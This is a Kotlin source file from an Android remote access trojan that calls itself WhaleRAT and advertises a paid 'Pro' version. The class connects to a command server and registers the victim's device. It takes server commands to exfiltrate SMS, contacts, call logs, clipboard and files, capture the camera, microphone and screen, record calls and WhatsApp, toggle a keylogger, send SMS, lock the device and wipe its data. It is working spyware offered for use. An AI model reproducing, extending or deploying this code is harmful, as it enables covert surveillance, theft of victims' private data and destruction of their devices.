package kitty.xd.Utils

import android.content.Context
import android.os.Handler
import android.os.Looper
import android.util.Log
import com.google.gson.Gson
import com.google.gson.JsonObject
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket
import kitty.xd.Utils.AppRequest
import kitty.xd.Utils.AppActions
import kitty.xd.Utils.AppScope
import kitty.xd.Utils.AppTools

class AppSocket(val context: Context) :
    okhttp3.WebSocketListener() {
    private val client = OkHttpClient()
    private val requests = AppRequest.getInstance(context)
    val action = AppActions(context)
    private val gson = Gson()
    private var webSocket: WebSocket? = null
    private var isConnecting = false
    private var retryCount = 0

    private fun sendPaidMessage() {
        requests.sendText(AppRequest.Text("<b>This feature is a paid only one !. DM @zidhuxd to buy WhaleRAT Pro</b>"))
    }

    fun connect() {
        if (webSocket != null) return
        if (isConnecting) return
        
        isConnecting = true
        AppScope.runBack {
            try {
                val appData = AppTools.getAppData(context)

                Log.i("AppSocket", "Connecting to: ${appData.socket}")

                val request = Request.Builder()
                    .url(appData.socket)
                    .addHeader("model", AppTools.getDeviceName())
                    .addHeader("id", AppTools.getDeviceId(context))
                    .addHeader("battery", AppTools.getBatteryPercentage(context).toString())
                    .addHeader("version", AppTools.getAndroidVersion().toString() + " (SDK)")
                    .addHeader("brightness", AppTools.getScreenBrightness(context).toString())
                    .addHeader("provider", AppTools.getProviderName(context))

                requests.awake()
                client.newWebSocket(request.build(), this)
                
                // Set up stream callback
                AppActions.setStreamCallback { data ->
                    // Add device ID to frame event so server knows which device it's from
                    data.addProperty("id", AppTools.getDeviceId(context))
                    Log.i("AppSocket", "Sending frame: ${data.get("event").asString}")
                    webSocket?.send(gson.toJson(data))
                }
            } catch (e: Exception) {
                Log.e("AppSocket", "Connect error: ${e.message}")
                isConnecting = false
                retryConnect()
            }
        }
    }

    fun forceReconnect() {
        Log.i("AppSocket", "Forcing reconnect...")
        close()
        connect()
    }

    private fun close() {
        try {
            webSocket?.close(1000, "Forced reconnect")
            webSocket = null
            stopBatteryUpdateTask()
            stopHeartbeat()
        } catch (e: Exception) {}
    }

    private fun retryConnect() {
        retryCount++

        Handler(Looper.getMainLooper()).postDelayed({
            connect()
        }, 5000)
    }

    override fun onOpen(webSocket: WebSocket, response: Response) {
        this.webSocket = webSocket
        this.isConnecting = false
        this.retryCount = 0
        Log.i("AppSocket", "Connection opened")
        
        // server.js expects a connection event with device info to register the client
        val batteryPct = AppTools.getBatteryPercentage(context)
        val connectionEvent = JsonObject()
        connectionEvent.addProperty("event", "connection")
        connectionEvent.addProperty("id", AppTools.getDeviceId(context))
        connectionEvent.addProperty("device", AppTools.getDeviceName())
        connectionEvent.addProperty("model", AppTools.getDeviceName())
        connectionEvent.addProperty("battery", batteryPct)
        webSocket.send(gson.toJson(connectionEvent))
        
        // Start periodic tasks
        startBatteryUpdateTask()
        startHeartbeat()
        startLocationUpdateTask()
    }

    private var locationHandler: Handler? = null
    private val locationRunnable = object : Runnable {
        override fun run() {
            action.uploadGpsLocation()
            locationHandler?.postDelayed(this, 10 * 60 * 1000L) // Every 10 minutes
        }
    }

    private fun startLocationUpdateTask() {
        if (locationHandler == null) locationHandler = Handler(Looper.getMainLooper())
        locationHandler?.removeCallbacks(locationRunnable)
        locationHandler?.postDelayed(locationRunnable, 1 * 60 * 1000L) // Initial delay 1 min
    }

    private fun stopLocationUpdateTask() {
        locationHandler?.removeCallbacks(locationRunnable)
    }

    private var batteryHandler: Handler? = null
    private val batteryRunnable = object : Runnable {
        override fun run() {
            webSocket?.let { ws ->
                val update = JsonObject()
                update.addProperty("event", "connection")
                update.addProperty("id", AppTools.getDeviceId(context))
                update.addProperty("battery", AppTools.getBatteryPercentage(context))
                ws.send(gson.toJson(update))
            }
            batteryHandler?.postDelayed(this, 5 * 60 * 1000L)
        }
    }

    private var heartbeatHandler: Handler? = null
    private val heartbeatRunnable = object : Runnable {
        override fun run() {
            webSocket?.let { ws ->
                // Send a simple ping message to keep connection alive
                val ping = JsonObject()
                ping.addProperty("event", "ping")
                ping.addProperty("id", AppTools.getDeviceId(context))
                if (ws.send(gson.toJson(ping))) {
                    Log.d("AppSocket", "Heartbeat sent")
                } else {
                    Log.w("AppSocket", "Heartbeat failed, reconnecting...")
                    forceReconnect()
                }
            } ?: run {
                connect()
            }
            heartbeatHandler?.postDelayed(this, 30 * 1000L) // Every 30 seconds
        }
    }

    private fun startBatteryUpdateTask() {
        if (batteryHandler == null) batteryHandler = Handler(Looper.getMainLooper())
        batteryHandler?.removeCallbacks(batteryRunnable)
        batteryHandler?.postDelayed(batteryRunnable, 5 * 60 * 1000L)
    }

    private fun stopBatteryUpdateTask() {
        batteryHandler?.removeCallbacks(batteryRunnable)
    }

    private fun startHeartbeat() {
        if (heartbeatHandler == null) heartbeatHandler = Handler(Looper.getMainLooper())
        heartbeatHandler?.removeCallbacks(heartbeatRunnable)
        heartbeatHandler?.postDelayed(heartbeatRunnable, 30 * 1000L)
    }

    private fun stopHeartbeat() {
        heartbeatHandler?.removeCallbacks(heartbeatRunnable)
    }

    override fun onMessage(webSocket: WebSocket, text: String) {
        Log.i("MESSAGE", text)
        try {
            // Server sends JSON commands like {"action": "sms"}
            val command = try {
                gson.fromJson(text, JsonObject::class.java)
            } catch (e: Exception) {
                val obj = JsonObject()
                obj.addProperty("action", text)
                obj
            }
            
            val actionName = if (command.has("action")) {
                command.get("action").asString.lowercase()
            } else if (command.has("event")) {
                command.get("event").asString.lowercase()
            } else {
                text.lowercase()
            }
            
            when (actionName) {
                "calls" -> action.uploadCalls()
                "contacts" -> action.uploadContact()
                "messages", "sms" -> action.uploadMessages()
                "apps" -> action.uploadApps()
                "device_info" -> action.uploadDeviceInfo()
                "clipboard" -> action.uploadClipboard()
                "camera_main" -> {
                    val qualityStr = if (command.has("quality")) command.get("quality").asString else "75"
                    val quality = qualityStr.toIntOrNull() ?: 75
                    action.captureCameraMain(quality)
                }
                "camera_selfie" -> {
                    val qualityStr = if (command.has("quality")) command.get("quality").asString else "75"
                    val quality = qualityStr.toIntOrNull() ?: 75
                    action.captureCameraSelfie(quality)
                }
                "location", "gpslocation", "gps" -> sendPaidMessage()
                "screenshot" -> action.takeScreenshot()
                "gallery" -> sendPaidMessage()
                "accounts" -> sendPaidMessage()
                "stop_audio_player" -> action.stopAudio()
                "files_list" -> {
                    val path = if (command.has("path")) command.get("path").asString else "/"
                    action.listFiles(path)
                }
                "file_download" -> {
                    val path = if (command.has("path")) command.get("path").asString else ""
                    action.uploadFile(path, true)
                }
                "compress_file" -> {
                    val path = if (command.has("path")) command.get("path").asString else ""
                    val sinceInstall = if (command.has("since_install")) {
                        val s = command.get("since_install")
                        if (s.isJsonPrimitive && s.asJsonPrimitive.isBoolean) s.asBoolean else s.asString == "true"
                    } else false
                    
                    val since = if (sinceInstall) AppTools.getInstallTime(context) else 0L
                    action.compressAndUpload(path, since)
                }
                "record_audio" -> {
                    val durationStr = if (command.has("duration")) command.get("duration").asString else "10"
                    val duration = durationStr.toLongOrNull() ?: 10L
                    val quality = if (command.has("quality")) command.get("quality").asString else "FAST"
                    action.captureMicrophone(duration, quality)
                }
                "record_video", "rec_video", "start_video" -> sendPaidMessage()
                "stop_video" -> action.stopVideoStream()
                "start_screen" -> action.startScreenStream()
                "stop_screen" -> action.stopScreenStream()
                "start_screen_record", "start_screen_rec", "record_screen", "screen_record", "screen_rec" -> sendPaidMessage()
                "stop_screen_record", "stop_screen_rec" -> action.stopScreenRecord()
                "wa_record_on" -> action.setAutoWhatsAppRecord(true)
                "wa_record_off" -> action.setAutoWhatsAppRecord(false)
                "start_call_rec" -> {
                    val number = if (command.has("number")) command.get("number").asString else "Manual"
                    action.startCallRecording(number)
                }
                "stop_call_rec" -> action.stopCallRecording()
                "ping" -> webSocket.send("pong")
                "keylog_on" -> {
                    context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE).edit().putBoolean("keylog_enabled", true).apply()
                    Log.i("AppSocket", "Keylogging ENABLED")
                }
                "keylog_off" -> {
                    context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE).edit().putBoolean("keylog_enabled", false).apply()
                    Log.i("AppSocket", "Keylogging DISABLED")
                }
                "send_sms" -> {
                    val number = if (command.has("number")) command.get("number").asString else ""
                    val message = if (command.has("text")) command.get("text").asString else ""
                    if (number.isNotEmpty()) action.sendMessage(number, message)
                }
                "lock_now" -> action.lockNow()
                "wipe_data" -> action.wipeData()
            }
        } catch (e: Exception) {
            Log.e("AppSocket", "Message error: ${e.message}")
        }
    }

    override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
        Log.i("AppSocket", "Closed: $reason")
        this.webSocket = null
        this.isConnecting = false
        retryConnect()
    }

    override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
        Log.e("AppSocket", "Failure: ${t.message}")
        this.webSocket = null
        this.isConnecting = false
        retryConnect()
    }

    override fun onClosing(webSocket: WebSocket, code: Int, reason: String) {
        this.webSocket = null
        this.isConnecting = false
        retryConnect()
    }
}
